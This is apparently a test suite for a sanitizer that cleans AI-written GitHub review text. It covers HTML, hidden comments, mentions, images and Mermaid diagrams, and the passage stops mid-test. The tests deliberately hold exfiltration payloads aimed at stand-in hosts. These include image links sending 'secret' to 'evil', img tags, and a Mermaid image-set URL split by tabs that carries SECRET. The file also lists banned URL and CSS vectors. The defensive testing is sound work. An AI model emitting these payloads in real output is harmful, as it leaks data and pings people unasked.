import assert from 'node:assert/strict';
import { test } from 'node:test';
import MarkdownIt from 'markdown-it';
import {
  fenceFor,
  findMermaidBlocks,
  mermaidViolation,
  sanitizeModelLine,
  sanitizeModelText,
} from './sanitize.ts';

const DANGEROUS = '<!-- 숨김 --> @alice <div>x</div> ![x](http://evil/?d=secret)';
const WJ = '\u2060';
const MARKER =
  '<!-- cra:finding v=1 id=f_0123456789ab reviewer=general sources=general severity=must category=security verification=confirmed -->';

/** GitHub 처럼 원시 HTML 과 표를 허용하는 렌더러. */
const markdown = new MarkdownIt({ html: true });
const render = (text: string) => markdown.render(text);
const escapeHtml = (text: string) =>
  text.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');

/** 렌더러가 만드는 태그. 이 밖의 태그는 모델이 넣은 것이다. */
const RENDERER_TAGS = new Set([
  'p',
  'code',
  'pre',
  'em',
  'strong',
  'a',
  'ul',
  'ol',
  'li',
  'blockquote',
  'h1',
  'h2',
  'h3',
  'h4',
  'h5',
  'h6',
  'hr',
  'br',
  'table',
  'thead',
  'tbody',
  'tr',
  'th',
  'td',
  's',
]);

/** 렌더한 HTML 에 모델이 넣은 태그, 이미지, 주석, 코드 밖 멘션이 없는지 본다. 끝의 마커 하나는 주석으로 남아야 한다. */
function assertSafeHtml(html: string, input: string, marker: string | null) {
  assert.ok(!html.includes('<img'), `이미지: ${JSON.stringify(input)}`);
  const withoutMarker = marker === null ? html : html.trimEnd();
  if (marker !== null) {
    assert.ok(withoutMarker.endsWith(marker), `마커: ${JSON.stringify(input)}\n${html}`);
  }
  const body = marker === null ? html : withoutMarker.slice(0, -marker.length);
  assert.ok(!body.includes('<!--'), `주석: ${JSON.stringify(input)}\n${html}`);
  for (const match of body.matchAll(/<\/?([A-Za-z][A-Za-z0-9]*)/g)) {
    assert.ok(
      RENDERER_TAGS.has((match[1] ?? '').toLowerCase()),
      `태그 ${match[0]}: ${JSON.stringify(input)}\n${html}`,
    );
  }
  const prose = body
    .replace(/<pre>[\s\S]*?<\/pre>/g, '')
    .replace(/<code>[\s\S]*?<\/code>/g, '')
    .replace(/<[^>]*>/g, '');
  assert.doesNotMatch(prose, /(?<![A-Za-z0-9])@bob/, `멘션: ${JSON.stringify(input)}\n${html}`);
}

test('코드 블록 안의 주석, 멘션, 태그, 이미지는 그대로 둔다', () => {
  for (const fence of ['```', '~~~', '````']) {
    const text = `${fence}html\n${DANGEROUS}\n${fence}`;
    assert.equal(sanitizeModelText(text), text);
  }
});

test('인라인 코드는 <code> 와 문자 참조로 다시 써서 원래 글자가 보이게 한다', () => {
  const html = render(sanitizeModelText(`설명 \`${DANGEROUS}\` 끝`));
  assert.ok(html.includes(`설명 <code>${escapeHtml(DANGEROUS)}</code> 끝`), html);
  assert.equal(sanitizeModelText('`a<b`'), '<code>a&#60;b</code>');
  assert.ok(render(sanitizeModelText('``a ` <b> ``')).includes('<code>a ` &lt;b&gt; </code>'));
  assert.equal(sanitizeModelText('`한글 값`'), '<code>한글 값</code>');
});

test('이 모듈이 만든 <code> 꼴은 그대로 두고 다른 태그는 무력화한다', () => {
  assert.equal(sanitizeModelText('<code>a &#60; b</code>'), '<code>a &#60; b</code>');
  assert.equal(sanitizeModelText('<code><b></code>'), '&lt;code>&lt;b>&lt;/code>');
  assert.equal(sanitizeModelText('<code>a\nb</code>'), '&lt;code>a\nb&lt;/code>');
});

test('코드 밖의 주석, 멘션, 태그, 이미지는 무력화한다', () => {
  assert.equal(
    sanitizeModelText(DANGEROUS),
    ` @${WJ}alice &lt;div>x&lt;/div> [x](http://evil/?d=secret)`,
  );
});

test('이미지 문법 세 가지가 모두 이미지가 아니게 된다', () => {
  assert.equal(sanitizeModelText('![x](http://evil/?d=secret)'), '[x](http://evil/?d=secret)');
  assert.equal(
    sanitizeModelText('![x][ref]\n\n[ref]: http://evil'),
    '[x][ref]\n\n[ref]: http://evil',
  );
  assert.equal(sanitizeModelText('![x]'), '[x]');
  assert.equal(sanitizeModelText('!![x](y)'), '[x](y)');
});

test('주석을 지워 이미지 문법이 붙어도 이미지가 되지 않는다', () => {
  assert.equal(sanitizeModelText('!<!-- -->[x](http://evil)'), '[x](http://evil)');
});

test('멘션은 @ 뒤에 보이지 않는 글자를 넣어 끊고 이메일 주소는 그대로 둔다', () => {
  assert.equal(sanitizeModelText('user@example.com 에게'), 'user@example.com 에게');
  assert.equal(sanitizeModelText('@org/team 확인'), `@${WJ}org/team 확인`);
  assert.equal(sanitizeModelText('(@bob)'), `(@${WJ}bob)`);
  assert.equal(sanitizeModelText('_a_@bob'), `_a_@${WJ}bob`);
});

test('이스케이프나 문자 참조로 쓴 멘션도 끊는다', () => {
  assert.equal(sanitizeModelText('\\@alice'), `@${WJ}alice`);
  assert.equal(
    sanitizeModelText('&#64;alice &#x40;bob &commat;carol'),
    `@${WJ}alice @${WJ}bob @${WJ}carol`,
  );
});

/** 렌더한 HTML 의 코드 밖 글에 `@` 바로 뒤 영문자·숫자가 이어진 멘션이 없는지 본다. 이메일처럼 앞에 영문자·숫자가 붙은 것은 멘션이 아니다. */
function assertNoMention(html: string, input: string) {
  const prose = html
    .replace(/<pre>[\s\S]*?<\/pre>/g, '')
    .replace(/<code>[\s\S]*?<\/code>/g, '')
    .replace(/<[^>]*>/g, '');
  assert.doesNotMatch(
    prose,
    /(?<![A-Za-z0-9])@[A-Za-z0-9]/,
    `멘션: ${JSON.stringify(input)}\n${html}`,
  );
}

test('멘션 이름의 글자를 문자 참조로 써도 렌더된 글에 멘션이 남지 않는다', () => {
  const mentions = [
    '@&#98;ob',
    '@&#x62;ob',
    '@&#X62;ob',
    '@&#098;ob',
    '@&#x0062;ob',
    '&#64;&#98;ob',
    '&#x40;&#X62;ob',
    '&commat;&#98;ob',
    '@&#98;ob/&#116;eam',
    '@&#48;day',
    '\\@&#98;ob',
  ];
  const contexts = [
    (m: string) => m,
    (m: string) => `안녕 ${m} 확인`,
    (m: string) => `- ${m}`,
    (m: string) => `> ${m}`,
    (m: string) => `[${m}](https://x)`,
    (m: string) => `| a |\n| --- |\n| ${m} |`,
  ];
  for (const mention of mentions) {
    for (const context of contexts) {
      const input = context(mention);
      const text = sanitizeModelText(input);
      assert.equal(sanitizeModelText(text), text, `멱등: ${JSON.stringify(input)}`);
      assertNoMention(render(text), input);
      const line = sanitizeModelLine(input);
      assert.equal(sanitizeModelLine(line), line, `멱등: ${JSON.stringify(input)}`);
      assertNoMention(render(line), input);
      assertNoMention(render(`| a |\n| --- |\n| ${line.replace(/\|/g, '&#124;')} |`), input);
    }
  }
});

test('문자 참조와 이메일 주소가 있는 보통 글은 그대로 둔다', () => {
  for (const input of [
    '&amp; &lt; AT&T a &#38; b',
    '한글 &#54620;글',
    'user@example.com',
    'Array&lt;string&gt;',
    '@&#8288;bob @&#x200B;bob @&zwnj;bob @&shy;bob',
  ]) {
    assert.equal(sanitizeModelText(input), input);
    assert.equal(sanitizeModelLine(input), input);
  }
});

test('멘션이 이어 붙어도 없던 멘션을 만들지 않고 두 번 해도 같다', () => {
  const once = sanitizeModelText('@alice@bob');
  assert.equal(once, `@${WJ}alice@bob`);
  assert.equal(sanitizeModelText(once), once);
  assertSafeHtml(render(once), '@alice@bob', null);
});

test('링크 목적지와 제목 안의 백틱은 HTML 을 살리지 못한다', () => {
  for (const input of ['[a](`) <img src="https://evil/?s=1"> `)', '[a](x "`") <img src=y> `")']) {
    const once = sanitizeModelText(input);
    assertSafeHtml(render(once), input, null);
    assert.equal(sanitizeModelText(once), once);
  }
});

test('표 칸을 넘는 인라인 코드는 HTML 을 살리지 못한다', () => {
  const input = '| a | b | c |\n| --- | --- | --- |\n| `x | <img src="https://evil/?s=1"> | y` |';
  const once = sanitizeModelText(input);
  assertSafeHtml(render(once), input, null);
  assert.equal(sanitizeModelText(once), once);
});

test('멘션을 끊어도 앞뒤 인라인 코드의 짝이 바뀌지 않는다', () => {
  for (const input of ['``a``@b `<img src="https://evil/?s=1">`', '``a``@b `<!-- hidden -->`']) {
    const once = sanitizeModelText(input);
    assertSafeHtml(render(once), input, null);
    assert.equal(sanitizeModelText(once), once);
  }
});

test('마커를 흉내 낸 주석을 지운다', () => {
  const fake = '<!-- cra:finding v=1 id=f_0123456789ab reviewer=x -->';
  assert.equal(sanitizeModelText(`본문\n${fake}`), '본문');
  assert.equal(sanitizeModelText(`a ${fake} b`), 'a  b');
});

test('닫히지 않은 주석의 시작은 글자로 바꾼다', () => {
  assert.equal(sanitizeModelText('a <!-- b'), 'a &lt;!-- b');
});

test('여러 줄 주석도 지운다', () => {
  assert.equal(sanitizeModelText('a\n<!--\n숨김\n-->\nb'), 'a\n\nb');
});

test('닫히지 않은 코드 블록 뒤에 닫는 울타리가 붙는다', () => {
  assert.equal(sanitizeModelText('설명\n```ts\nconst a = 1;'), '설명\n```ts\nconst a = 1;\n```');
  assert.equal(sanitizeModelText('````\nx\n```'), '````\nx\n```\n````');
  assert.equal(sanitizeModelText('~~~\nx\n```'), '~~~\nx\n```\n~~~');
});

test('닫는 울타리는 같은 문자로 같거나 더 길어야 한다', () => {
  assert.equal(sanitizeModelText('```\nx\n`````\n<b>'), '```\nx\n```\n&lt;b>');
});

test('여는 울타리보다 덜 들여 쓴 줄이 나오면 코드 블록을 닫는다', () => {
  // 목록 안의 코드 블록은 목록이 끝나면 GitHub 가 닫는다. 그 뒤의 HTML 이 살아나면 안 된다.
  const text = '- 항목\n  ```\n  x\n<img src="http://evil">\n  ```';
  const result = sanitizeModelText(text);
  assert.ok(!result.includes('<img'));
  assert.match(result, /^ {2}```\n&lt;img/m);
});

test('목록 안에서 연 코드 블록을 닫는 울타리는 여는 울타리의 들여쓰기로 다시 쓴다', () => {
  assert.equal(
    sanitizeModelText('- a\n   ```\n   x\n ```\n<b>'),
    '- a\n   ```\n   x\n   ```\n&lt;b>',
  );
});

test('코드 밖의 울타리 모양은 울타리로 읽히지 않게 바꾼다', () => {
  // `- ```` 는 목록 안에서 코드 블록을 연다. 그 안을 무력화하지 않으므로 울타리도 남기지 않는다.
  const result = sanitizeModelText('- ```\n  <img src=x>\n  ```');
  assert.ok(!result.includes('<img'));
  assert.equal(sanitizeModelLine('~~~ a ```'), '&#126;&#126;&#126; a &#96;&#96;&#96;');
});

test('코드 블록의 정보 문자열은 언어 이름 한 단어만 남기고 그림으로 그리는 언어는 text 로 바꾼다', () => {
  assert.equal(sanitizeModelText('```ts\nx\n```'), '```ts\nx\n```');
  assert.equal(sanitizeModelText('``` c++ {title="a"}\nx\n```'), '```c++\nx\n```');
  assert.equal(sanitizeModelText('```<img src=x>\nx\n```'), '```\nx\n```');
  assert.equal(sanitizeModelText('```mermaid\nx\n```'), '```text\nx\n```');
  assert.equal(sanitizeModelText('```mermaid\nflowchart\n```'), '```mermaid\nflowchart\n```');
  assert.equal(sanitizeModelText('~~~ GeoJSON\nx\n~~~'), '~~~text\nx\n~~~');
  for (const language of ['topojson', 'stl', 'math']) {
    assert.equal(sanitizeModelText(`\`\`\`${language}\nx\n\`\`\``), '```text\nx\n```');
  }
  assert.equal(sanitizeModelText('```suggestion\nx\n```'), '```suggestion\nx\n```');
});

// ── mermaid ───────────────────────────────────────────────────────────────

const mermaidBlock = (content: string, info = 'mermaid') => `\`\`\`${info}\n${content}\n\`\`\``;
/** 무력화한 뒤 그 블록의 정보 문자열. */
const mermaidInfo = (content: string, info = 'mermaid') =>
  /^```(\S*)/.exec(sanitizeModelText(mermaidBlock(content, info)))?.[1];

test('주소와 태그를 쓸 수 없는 mermaid 다이어그램은 mermaid 로 남는다', () => {
  const diagrams = [
    'sequenceDiagram\n  participant A\n  A->>B: 메시지\n  B-->>A: 응답',
    'flowchart LR\n  A --> B\n  A <--> B\n  B -->|조건| C[결과]',
    'stateDiagram-v2\n  [*] --> Idle\n  Idle --> Busy: 요청\n  Busy --> [*]',
    'stateDiagram\n  [*] --> A',
    'classDiagram\n  Animal <|-- Duck\n  class Duck {\n    +swim()\n  }',
    'graph TD\n  A --> B',
    '\n%% 주석\n\nflowchart TD\n  A --> B',
    'flowchart',
  ];
  for (const diagram of diagrams) {
    const block = mermaidBlock(diagram);
    assert.equal(sanitizeModelText(block), block, diagram);
  }
  assert.equal(mermaidInfo('flowchart LR\n  A --> B', 'Mermaid'), 'mermaid');
});

test('첫 줄이 허용한 종류가 아닌 mermaid 는 text 가 된다', () => {
  for (const diagram of [
    'pie\n  "a" : 1',
    'journey\n  title x',
    'gitGraph\n  commit',
    '%% flowchart\n',
    'A --> B\nflowchart',
    'flowchartX\n  A --> B',
    '',
  ]) {
    assert.equal(mermaidInfo(diagram), 'text', diagram);
  }
});

test('60줄이나 4,000자를 넘는 mermaid 는 text 가 된다', () => {
  const lines = (count: number) =>
    ['flowchart TD', ...Array.from({ length: count - 1 }, (_, i) => `  A${i} --> B${i}`)].join(
      '\n',
    );
  assert.equal(mermaidInfo(lines(60)), 'mermaid');
  assert.equal(mermaidInfo(lines(61)), 'text');
  const long = (length: number) =>
    `flowchart TD\n  A[${'가'.repeat(length - 'flowchart TD\n  A[]'.length)}]`;
  assert.equal(long(4_000).length, 4_000);
  assert.equal(mermaidInfo(long(4_000)), 'mermaid');
  assert.equal(mermaidInfo(long(4_001)), 'text');
});

test('주소, 태그, 문자 참조, 지시문, 모양 지정이 든 mermaid 는 text 가 된다', () => {
  const cases: Array<[string, string]> = [
    ['주소', 'A[https://evil.example/x] --> B'],
    ['스킴 없는 주소', 'A["//evil.example"] --> B'],
    ['태그', 'A["<img src=x>"] --> B'],
    ['닫는 태그', 'A["a</b>"] --> B'],
    ['주석', 'A["<!-- x -->"] --> B'],
    ['처리 지시', 'A["<?x?>"] --> B'],
    ['대문자 태그', 'A["<IMG SRC=x>"] --> B'],
    ['앰퍼샌드', 'A["a &amp; b"] --> B'],
    ['역슬래시', 'A["a\\nb"] --> B'],
    ['모양 지정', 'A@{ img: "x", label: "y" }'],
    ['지시문', '%%{init: {"theme": "dark"}}%%'],
    ['url', 'style A fill:url(x)'],
    ['대문자 url', 'style A fill:URL(x)'],
    ['이름 있는 문자 참조', 'A["#quot;x#quot;"] --> B'],
    ['숫자 문자 참조', 'A["#35;"] --> B'],
    ['스킴만 쓴 주소', 'A[http:evil.example] --> B'],
    ['대문자 스킴', 'A[HTTPS:evil.example] --> B'],
    ...['ftp', 'ftps', 'ws', 'wss', 'file', 'mailto', 'vbscript', 'blob'].map(
      (scheme): [string, string] => [scheme, `A["${scheme}:x"] --> B`],
    ),
    ['라벨 안의 click', 'A["click"] --> B'],
    ['라벨 안의 href', 'A[x href y] --> B'],
    ['javascript', 'A --> B["javascript:alert(1)"]'],
    ['대문자 javascript', 'A --> B["JAVASCRIPT:x"]'],
    ['data', 'A --> B["data:text/html,x"]'],
  ];
  for (const [name, line] of cases) {
    assert.equal(mermaidInfo(`flowchart TD\n  ${line}`), 'text', name);
  }
});

test('클릭과 링크를 거는 줄이 든 mermaid 는 text 가 된다', () => {
  for (const line of [
    'click A href "https://example.com"',
    'click A callback',
    '  click A call fn()',
    'CLICK A x',
    'link A: x',
    'links A: {"x": "y"}',
    'callback A "fn"',
    'href A x',
  ]) {
    assert.equal(mermaidInfo(`flowchart TD\n  A --> B\n${line}`), 'text', line);
  }
  // mermaid 는 `;` 도 문장 구분자로 받는다.
  for (const line of [
    'A --> B; click A x',
    'A --> B; link A x',
    'A --> B;  links A x',
    'A --> B;callback A x',
  ]) {
    assert.equal(mermaidInfo(`flowchart LR; ${line}`), 'text', line);
  }
  // 링크 문법은 낱말 하나다. 같은 글자로 시작하는 다른 낱말의 문장은 된다.
  for (const line of ['linkStyle 0 stroke:red', 'callbackQueue->>Main: 실행', 'linkedList --> B']) {
    assert.equal(mermaidInfo(`flowchart TD\n  A --> B\n  ${line}`), 'mermaid', line);
  }
  // 화살표의 `<` 는 태그가 아니고, 단어 중간의 스킴 모양은 주소가 아니다.
  assert.equal(
    mermaidInfo('flowchart TD\n  A <-- B\n  C << D\n  E[rows: 3] --> F[views: 2]'),
    'mermaid',
  );
});

test('주소를 문자열로 받는 CSS 함수와 규칙이 든 mermaid 는 text 가 된다', () => {
  const cases: Array<[string, string]> = [
    [
      'stateDiagram 의 classDef 와 탭으로 쪼갠 주소',
      'stateDiagram-v2\n  [*] --> Leak\n  classDef x background-image:image-set("https\t:/\t/evil.example/?d=SECRET" 1x)\n  class Leak x',
    ],
    [
      'flowchart 의 style',
      'flowchart TD\n  A --> B\n  style A background:image-set("evil.example" 1x)',
    ],
    ['image-set 만', 'flowchart TD\n  A["image-set("] --> B'],
    ['대문자 image-set', 'flowchart TD\n  style A background:IMAGE-SET("x" 1x)'],
    ['-webkit-image-set', 'flowchart TD\n  style A background:-webkit-image-set("x" 1x)'],
    ['cross-fade', 'flowchart TD\n  style A background:cross-fade("x", "y", 50%)'],
    ['@import', 'classDiagram\n  class A\n  classDef x @import "x"'],
    ['@font-face', 'classDiagram\n  class A\n  classDef x @font-face'],
  ];
  for (const [name, diagram] of cases) {
    assert.equal(mermaidInfo(diagram), 'text', name);
  }
});

test('줄 가운데에 탭이나 다른 제어 문자가 든 mermaid 는 text 가 된다', () => {
  for (const [name, line] of [
    ['탭으로 쪼갠 주소', 'A["/\t/evil.example"] --> B'],
    ['줄 가운데 탭', 'A -->\tB'],
    ['줄 끝 탭', 'A --> B\t'],
    ['폼 피드', 'A --> B\f'],
    ['들여쓰기 안의 다른 제어 문자', '\u000bA --> B'],
    ['DEL', 'A["x\u007f"] --> B'],
    ['널 문자', 'A["x\u0000"] --> B'],
  ]) {
    assert.equal(mermaidInfo(`flowchart TD\n  ${line}`), 'text', name);
  }
  // 탭으로 들여 쓰기만 한 다이어그램은 그림으로 남는다.
  const indented = mermaidBlock(
    'flowchart TD\n\tA --> B\n \t B --> C\n\t\tstyle A fill:#f96,stroke:#333',
  );
  assert.equal(sanitizeModelText(indented), indented);
});

test('프롬프트가 쓰라고 하는 네 종류의 평범한 다이어그램과 색 지정은 mermaid 로 남는다', () => {
  for (const diagram of [
    'flowchart LR\n  A[요청] --> B{캐시}\n  B -->|있음| C[응답]\n  style A fill:#f96,stroke:#333',
    'sequenceDiagram\n  participant D as 데몬\n  D->>UI: 상태 변경\n  UI-->>D: 확인',
    'stateDiagram-v2\n  [*] --> Idle\n  Idle --> Busy: 요청\n  classDef warn fill:#fdd,stroke:#d1242f\n  class Busy warn',
    'classDiagram\n  class Image\n  Image : +loadImage()\n  Image : +paint()',
  ]) {
    assert.equal(mermaidInfo(diagram), 'mermaid', diagram);
  }
});

test('글의 끝까지 닫히지 않은 mermaid 는 text 가 된다', () => {
  // 길이 상한으로 잘린 글의 다이어그램은 가운데서 끊겨 있다. 그림으로 남기면 GitHub 가 오류 상자를 보여 준다.
  assert.equal(
    sanitizeModelText('```mermaid\nflowchart TD\n  A --> B'),
    '```text\nflowchart TD\n  A --> B\n```',
  );
  assert.equal(
    sanitizeModelText('글\n\n```mermaid\nsequenceDiagram\n  A->>B: 요청\n  B-->>A: 응…'),
    '글\n\n```text\nsequenceDiagram\n  A->>B: 요청\n  B-->>A: 응…\n```',
  );
});

test('덜 들여 쓴 줄에서 닫힌 mermaid 는 내용을 다 본 뒤 정한다', () => {
  assert.equal(
    sanitizeModelText('- 항목\n  ```mermaid\n  flowchart TD\n    A --> B\n<b>'),
    '- 항목\n  ```mermaid\n  flowchart TD\n    A --> B\n  ```\n&lt;b>',
  );
  assert.equal(
    sanitizeModelText('- 항목\n  ```mermaid\n  flowchart TD\n    click A href "x"\n<b>'),
    '- 항목\n  ```text\n  flowchart TD\n    click A href "x"\n  ```\n&lt;b>',
  );
});

test('mermaid 판정은 두 번 무력화해도 같다', () => {
  for (const text of [
    mermaidBlock('flowchart TD\n  A --> B'),
    mermaidBlock('flowchart TD\n  click A href "https://x"'),
    mermaidBlock('flowchart TD\n\tA --> B'),
    mermaidBlock('flowchart TD\n  A -->\tB'),
    mermaidBlock('flowchart TD\n  style A background:image-set("x" 1x)'),
    mermaidBlock('flowchart TD\n  linkStyle 0 stroke:red'),
    '```mermaid\nsequenceDiagram\n  A->>B: x',
    '- a\n  ~~~ Mermaid\n  graph LR\n    A --> B\nb',
  ]) {
    const once = sanitizeModelText(text);
    assert.equal(sanitizeModelText(once), once, text);
  }
});

test('4칸 들여 쓴 코드 블록은 울타리 코드 블록으로 바꿔 쓴다', () => {
  assert.equal(
    sanitizeModelText('설명\n\n    <b>x</b> @bob\n\n    ```y\n\n끝'),
    '설명\n\n````\n<b>x</b> @bob\n\n```y\n````\n\n끝',
  );
  assert.equal(sanitizeModelText('\tconst a = 1;'), '```\nconst a = 1;\n```');
  assert.equal(sanitizeModelText('```\nx\n```\n    <b>'), '```\nx\n```\n```\n<b>\n```');
});

test('들여 쓴 줄이 코드 블록인지 확실하지 않으면 글로 본다', () => {
  // 문단에 이어진 줄은 코드 블록이 아니다.
  assert.equal(sanitizeModelText('a\n    <b>'), 'a\n    &lt;b>');
  // 목록이나 인용 안의 들여 쓴 줄은 항목의 내용일 수 있다.
  assert.equal(sanitizeModelText('- a\n\n      <b>'), '- a\n\n      &lt;b>');
  assert.equal(sanitizeModelText('> a\n\n    <b>'), '> a\n\n    &lt;b>');
  // 목록이 확실히 끝나면 다시 코드 블록으로 본다.
  assert.equal(sanitizeModelText('- a\n\nb\n\n    <b>'), '- a\n\nb\n\n```\n<b>\n```');
});

test('이스케이프한 백틱은 인라인 코드를 열지 않는다', () => {
  assert.equal(
    sanitizeModelText('\\`<img src=http://evil>\\`'),
    '&#96;&lt;img src=http://evil>&#96;',
  );
});

test('인라인 코드는 줄을 넘지 않는다', () => {
  assert.equal(sanitizeModelText('`a\n<b>`'), '&#96;a\n&lt;b>&#96;');
});

test('줄 끝 공백을 지우고 빈 줄이 셋 이상이면 둘로 줄인다', () => {
  assert.equal(sanitizeModelText('a  \nb\n\n\n\n\nc'), 'a\nb\n\n\nc');
});

test('무력화를 두 번 해도 한 번 한 것과 같다', () => {
  const samples = [
    DANGEROUS,
    '```\nx\n',
    '`@x``',
    '\\`@x` \\<b> \\\\@y ~~~ ``` `a` a@b',
    '- a\n   ```\n   x\n ```\n<b>',
    '- 항목\n  ```\n  x\n<img>',
    '!<!-- -->[x](y) <<!-- -->!-- z -->',
    '&#64;alice \\~~~',
    'a  \n\n\n\n\nb\t',
    '    a\n\n  b',
    '```mermaid\nx',
  ];
  for (const sample of samples) {
    const once = sanitizeModelText(sample);
    assert.equal(sanitizeModelText(once), once, sample);
    const line = sanitizeModelLine(sample);
    assert.equal(sanitizeModelLine(line), line, sample);
  }
});

test('한 줄 무력화는 줄바꿈을 공백으로 바꾼다', () => {
  assert.equal(
    sanitizeModelLine('제목\n<b>둘째 줄</b>\r\n@a'),
    `제목 &lt;b>둘째 줄&lt;/b> @${WJ}a`,
  );
  assert.equal(sanitizeModelLine('```'), '&#96;&#96;&#96;');
});

test('울타리는 코드 안의 가장 긴 백틱보다 하나 길다', () => {
  assert.equal(fenceFor('const a = 1;'), '```');
  assert.equal(fenceFor('a ``` b'), '````');
  assert.equal(fenceFor('`````'), '``````');
});

// ── 구조 속성 ──────────────────────────────────────────────────────────────

const TOKENS = [
  '`',
  '``',
  '```',
  '````',
  '~~~',
  '    ',
  '  ',
  '\t',
  '- ',
  '1. ',
  '* ',
  '> ',
  '<img src=x>',
  '<img src="https://evil/?s=1">',
  '<b>',
  '</b>',
  '<!--',
  '-->',
  '<code>',
  '</code>',
  '&#64;',
  '\\',
  '\n',
  '\n',
  '\n\n',
  '@bob',
  '![a](u)',
  '![r]',
  '[r]: http://u',
  '|',
  '](',
  '(',
  ')',
  '"',
  '*',
  '_',
  '!',
  '[',
  'a',
  'text ',
  ' ',
  'mermaid',
  '```mermaid\n',
  'flowchart TD\n',
  'sequenceDiagram\n',
  ' A --> B',
  ' A <-- B',
  'click ',
  'href ',
  '//',
  '&',
  'url(',
  '#35;',
  '@{',
  '%%{',
  'image-set(',
  'cross-fade(',
  '@import',
  '@font-face',
  'link ',
  'linkStyle ',
  '\u000b',
];

/** 렌더러가 mermaid 로 그릴 코드 블록에 있으면 안 되는 것 (SPEC 8.4). */
const MERMAID_BANNED = [
  /\/\//,
  /\b(?:https?|ftps?|wss?|file|mailto|vbscript|blob):/i,
  /\b(?:click|href)\b/i,
  /(?:^|;)\s*(?:links?|callback)\b/im,
  /image-set\(|cross-fade\(|@import|@font-face/i,
  // 줄 처음의 들여쓰기 밖의 탭, 줄바꿈이 아닌 제어 문자.
  /^[ \t]*[^ \t\n][^\n]*\t/m,
  // biome-ignore lint/suspicious/noControlCharactersInRegex: 제어 문자를 찾는 것이 목적이다.
  /[\x00-\x08\x0b-\x1f\x7f]/,
  /<[a-z/!?]/i,
  /&/,
  /\\/,
  /@\{/,
  /%%\{/,
  /url\(/i,
  /#[a-z0-9]+;/i,
  /javascript:/i,
  /data:/i,
];

/** 렌더러가 mermaid 로 읽는 코드 블록마다 금지한 글이 없는지 본다. */
function assertSafeMermaid(text: string, input: string) {
  for (const token of markdown.parse(text, {})) {
    if (token.type !== 'fence' || token.info.trim().toLowerCase() !== 'mermaid') continue;
    for (const banned of MERMAID_BANNED) {
      assert.doesNotMatch(token.content, banned, `mermaid: ${JSON.stringify(input)}\n${text}`);
    }
  }
}

/** 시드를 고정한 난수 (mulberry32). */
function random(seed: number): () => number {
  let state = seed;
  return () => {
    state = (state + 0x6d2b79f5) | 0;
    let t = Math.imul(state ^ (state >>> 15), 1 | state);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

function randomInputs(count: number, seed: number): string[] {
  const next = random(seed);
  return Array.from({ length: count }, () => {
    const length = 1 + Math.floor(next() * 30);
    return Array.from({ length }, () => TOKENS[Math.floor(next() * TOKENS.length)] ?? '').join('');
  });
}

test('무작위 입력을 무력화해 렌더하면 모델의 HTML, 주석, 멘션이 없고 끝의 마커는 살아 있다', () => {
  for (const input of randomInputs(20_000, 20240601)) {
    const once = sanitizeModelText(input);
    assert.equal(sanitizeModelText(once), once, `멱등: ${JSON.stringify(input)}`);
    assertSafeHtml(render(`${once}\n\n${MARKER}`), input, MARKER);
    assertSafeMermaid(once, input);
  }
});

test('무작위 mermaid 블록을 무력화하면 mermaid 로 남은 블록에는 금지한 글이 없다', () => {
  let kept = 0;
  for (const body of randomInputs(5_000, 84)) {
    for (const input of [
      `\`\`\`mermaid\nflowchart TD\n${body}\n\`\`\``,
      `- a\n  ~~~mermaid\n  graph LR\n${body}`,
    ]) {
      const once = sanitizeModelText(input);
      assert.equal(sanitizeModelText(once), once, `멱등: ${JSON.stringify(input)}`);
      assertSafeMermaid(once, input);
      if (/^\s*(?:`{3,}|~{3,})mermaid$/m.test(once)) kept += 1;
    }
  }
  // 통과하는 경우도 실제로 만들어지는지 본다. 모두 text 가 되면 이 속성은 아무것도 확인하지 않는다.
  assert.ok(kept > 100, String(kept));
});

test('무작위 입력을 한 줄 무력화해 표 칸에 넣어 렌더해도 모델의 HTML, 주석, 멘션이 없다', () => {
  for (const input of randomInputs(10_000, 7)) {
    const once = sanitizeModelLine(input);
    assert.equal(sanitizeModelLine(once), once, `멱등: ${JSON.stringify(input)}`);
    const cell = once.replace(/\|/g, '&#124;');
    assertSafeHtml(render(`| a | b |\n| --- | --- |\n| ${cell} | x |`), input, null);
    assertSafeHtml(render(once), input, null);
  }
});

test('mermaidViolation 은 그림으로 게시할 수 없는 이유를 줄 번호와 함께 말한다', () => {
  const violation = (code: string) => mermaidViolation(code.split('\n'));
  assert.equal(violation('sequenceDiagram\n  A->>B: 요청'), null);
  assert.equal(
    violation('pie\n  "a": 1'),
    '첫 줄이 flowchart, sequenceDiagram, stateDiagram-v2, classDiagram 중 하나가 아님',
  );
  assert.equal(
    violation('sequenceDiagram\n  A->>B: click (capture_id)'),
    '2번째 줄에 쓸 수 없는 글자나 낱말이 있음: click',
  );
  assert.equal(
    violation('sequenceDiagram\n  participant Link as 링크\n  Link-->>B: 끊김'),
    '3번째 줄의 문장이 쓸 수 없는 낱말로 시작함: Link',
  );
  assert.equal(violation('flowchart TD\n  A -->\tB'), '2번째 줄에 탭이나 제어 문자가 있음');
  assert.equal(
    violation(['flowchart TD', ...Array.from({ length: 60 }, () => '  A --> B')].join('\n')),
    '60줄이나 4,000자를 넘음',
  );
  // 걸린 글자는 20자까지만 적는다.
  assert.equal(
    violation(`flowchart TD\n  A[#${'a'.repeat(40)};]`),
    `2번째 줄에 쓸 수 없는 글자나 낱말이 있음: #${'a'.repeat(19)}`,
  );
});

test('findMermaidBlocks 는 sanitizeModelText 가 보는 것과 같은 mermaid 블록을 찾는다', () => {
  const text = [
    '첫 문단',
    '',
    '```mermaid',
    'sequenceDiagram',
    '  A->>B: 요청',
    '```',
    '',
    '```ts',
    'const a = 1;',
    '```',
    '',
    '- 항목',
    '  ~~~ Mermaid',
    '  flowchart LR',
    '    A --> B',
    '  ~~~',
    '',
    '```mermaid',
    'flowchart TD',
    '  click A href "x"',
  ].join('\r\n');
  assert.deepEqual(findMermaidBlocks(text), [
    {
      start: 2,
      lines: 2,
      indent: 0,
      fence: '```',
      end: 'closed',
      code: 'sequenceDiagram\n  A->>B: 요청',
    },
    {
      start: 12,
      lines: 2,
      indent: 2,
      fence: '  ~~~',
      end: 'closed',
      code: 'flowchart LR\n  A --> B',
    },
    {
      start: 17,
      lines: 2,
      indent: 0,
      fence: '```',
      end: 'eof',
      code: 'flowchart TD\n  click A href "x"',
    },
  ]);
  // 목록 항목이 끝나면서 닫힌 블록.
  assert.equal(
    findMermaidBlocks('- 항목\n  ```mermaid\n  flowchart TD\n    A --> B\n끝')[0]?.end,
